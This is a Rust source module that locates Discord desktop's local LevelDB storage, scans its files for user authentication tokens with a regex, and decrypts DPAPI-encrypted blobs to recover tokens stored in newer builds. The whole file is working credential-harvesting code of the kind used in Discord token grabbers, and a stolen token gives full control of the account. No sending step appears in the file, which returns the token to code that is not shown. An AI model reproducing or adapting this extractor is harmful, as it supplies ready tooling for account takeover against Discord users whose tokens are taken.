//! Extract the logged-in Discord user token from Discord's local LevelDB storage.
//!
//! Discord desktop (Electron/Chromium) stores auth tokens in:
//!   %APPDATA%\<variant>\Local Storage\leveldb\
//!
//! Two storage modes exist depending on Discord version:
//!   1. Plain  — token appears as a UTF-8 string in .ldb/.log files (pre-safeStorage)
//!   2. DPAPI  — token is encrypted via Windows CryptProtectData; blob starts with the
//!               DPAPI magic header and must be decrypted before the token is visible.
//!              (Windows-only; safeStorage builds of Discord desktop)
//!
//! Token format validated by regex:
//!   <base64_user_id (24-28 chars)>.<timestamp (6 chars)>.<hmac (27-38 chars)>
//!
//! Concurrency: all I/O is synchronous; call from a blocking task (`spawn_blocking`).

use std::path::PathBuf;

use regex::Regex;

// ── constants ──────────────────────────────────────────────────────────────────

/// Regex that matches all known Discord user token formats.
/// Bot tokens start with "Bot " and are excluded automatically by the dot-structure requirement.
const TOKEN_REGEX: &str =
    r"[A-Za-z0-9_-]{24,28}\.[A-Za-z0-9_-]{6}\.[A-Za-z0-9_-]{27,38}";

/// First 8 bytes of a Windows DPAPI-encrypted blob (CRYPTPROTECT_BLOB header magic).
#[cfg(windows)]
const DPAPI_MAGIC: &[u8] = &[0x01, 0x00, 0x00, 0x00, 0xd0, 0x8c, 0x9d, 0xdf];

/// Discord app variants to check, in preference order.
const DISCORD_VARIANTS: &[&str] = &[
    "discord",
    "discordptb",
    "discordcanary",
    "discorddevelopment",
];

// ── public entry point ─────────────────────────────────────────────────────────

/// Scan all Discord variant leveldb directories for the active user token.
/// Returns the first valid token found, or None if Discord is not installed /
/// not logged in / encrypted and DPAPI unavailable.
///
/// Run via `tokio::task::spawn_blocking` — this does synchronous file I/O.
pub fn extract_discord_token() -> Option<String> {
    let re = Regex::new(TOKEN_REGEX).expect("static regex is valid");
    let dirs = find_leveldb_dirs();

    if dirs.is_empty() {
        tracing::warn!("token extractor: no Discord installation found in %APPDATA%");
        return None;
    }

    for dir in &dirs {
        tracing::debug!("token extractor: scanning {}", dir.display());
        let files = read_leveldb_files(dir);

        // Method 1: plain-text search — works on older Discord / no safeStorage
        if let Some(token) = search_plain_token(&files, &re) {
            tracing::info!("token extractor: found plain token in {}", dir.display());
            return Some(token);
        }

        // Method 2: DPAPI-encrypted blobs — newer Discord on Windows
        #[cfg(windows)]
        if let Some(token) = search_dpapi_token(&files, &re) {
            tracing::info!("token extractor: found DPAPI-encrypted token in {}", dir.display());
            return Some(token);
        }
    }

    tracing::warn!("token extractor: no token found — Discord may not be logged in or uses an unsupported storage format");
    None
}

// ── filesystem helpers ─────────────────────────────────────────────────────────

fn find_leveldb_dirs() -> Vec<PathBuf> {
    // %APPDATA% is set on all Windows versions; on other platforms Discord paths differ
    let base = match std::env::var("APPDATA") {
        Ok(v) => PathBuf::from(v),
        Err(_) => {
            // Fallback for Linux (~/.config) and macOS (~/Library/Application Support)
            if let Some(home) = std::env::var("HOME").ok() {
                let h = PathBuf::from(home);
                // Try common Linux path
                h.join(".config")
            } else {
                return Vec::new();
            }
        }
    };

    DISCORD_VARIANTS
        .iter()
        .map(|name| base.join(name).join("Local Storage").join("leveldb"))
        .filter(|p| p.is_dir())
        .collect()
}

/// Read every .ldb and .log file in the given leveldb directory.
/// Files that can't be read are skipped silently.
fn read_leveldb_files(dir: &PathBuf) -> Vec<Vec<u8>> {
    let Ok(entries) = std::fs::read_dir(dir) else {
        return Vec::new();
    };
    entries
        .flatten()
        .filter_map(|e| {
            let path = e.path();
            let ext = path.extension().and_then(|x| x.to_str()).unwrap_or("");
            if matches!(ext, "ldb" | "log") {
                std::fs::read(&path).ok()
            } else {
                None
            }
        })
        .collect()
}

// ── search methods ─────────────────────────────────────────────────────────────

/// Method 1: treat file bytes as lossy UTF-8 and run the token regex.
/// Finds tokens stored as plain strings in pre-safeStorage Discord builds.
fn search_plain_token(files: &[Vec<u8>], re: &Regex) -> Option<String> {
    for data in files {
        let text = String::from_utf8_lossy(data);
        if let Some(m) = re.find(text.as_ref()) {
            return Some(m.as_str().to_owned());
        }
    }
    None
}

/// Method 2: scan for DPAPI blob headers, decrypt each candidate, then regex-check.
/// Only compiled on Windows where CryptUnprotectData is available.
#[cfg(windows)]
fn search_dpapi_token(files: &[Vec<u8>], re: &Regex) -> Option<String> {
    for data in files {
        let mut offset = 0usize;
        while offset + DPAPI_MAGIC.len() < data.len() {
            if data[offset..].starts_with(DPAPI_MAGIC) {
                // Pass the full remaining slice — CryptUnprotectData reads the blob's
                // internal length and ignores trailing bytes.
                // SAFETY: documented inside dpapi_decrypt
                if let Some(plaintext) = unsafe { dpapi_decrypt(&data[offset..]) } {
                    if let Ok(text) = String::from_utf8(plaintext) {
                        if let Some(m) = re.find(&text) {
                            return Some(m.as_str().to_owned());
                        }
                    }
                }
                // Advance past this magic match to avoid re-trying it
                offset += DPAPI_MAGIC.len();
            } else {
                offset += 1;
            }
        }
    }
    None
}

/// Decrypt a Windows DPAPI-encrypted blob using CryptUnprotectData.
///
/// # Safety
/// - `ciphertext` must be a valid, non-null byte slice.
/// - `data_out.pbData` is allocated by the OS via LocalAlloc; we copy it into a Vec
///   before calling LocalFree, ensuring the Vec never aliases the freed allocation.
/// - We only dereference `data_out.pbData` after confirming the API returned non-zero.
/// - `ciphertext.as_ptr() as *mut u8` is safe because CryptUnprotectData takes the
///   input as a *const-compatible pointer and does not write through it.
#[cfg(windows)]
unsafe fn dpapi_decrypt(ciphertext: &[u8]) -> Option<Vec<u8>> {
    use windows_sys::Win32::Foundation::LocalFree;
    use windows_sys::Win32::Security::Cryptography::{CryptUnprotectData, CRYPT_INTEGER_BLOB};

    // cbData is u32; leveldb files are always well under 4 GiB
    #[allow(clippy::cast_possible_truncation)]
    let mut data_in = CRYPT_INTEGER_BLOB {
        cbData: ciphertext.len() as u32,
        pbData: ciphertext.as_ptr() as *mut u8,
    };
    let mut data_out = CRYPT_INTEGER_BLOB {
        cbData: 0,
        pbData: std::ptr::null_mut(),
    };

    // Edition 2024: each unsafe operation inside an unsafe fn requires its own block.
    let ok = unsafe {
        CryptUnprotectData(
            &mut data_in,
            std::ptr::null_mut(), // ppszDataDescr — not needed
            std::ptr::null_mut(), // pOptionalEntropy
            std::ptr::null_mut(), // pvReserved
            std::ptr::null_mut(), // pPromptStruct — no UI prompt
            0,                    // dwFlags
            &mut data_out,
        )
    };

    if ok == 0 {
        return None; // decryption failed — wrong key, wrong machine, truncated blob
    }

    // Copy decrypted bytes before freeing the OS allocation
    let result = unsafe {
        std::slice::from_raw_parts(data_out.pbData, data_out.cbData as usize).to_vec()
    };

    unsafe { LocalFree(data_out.pbData.cast()) };

    Some(result)
}
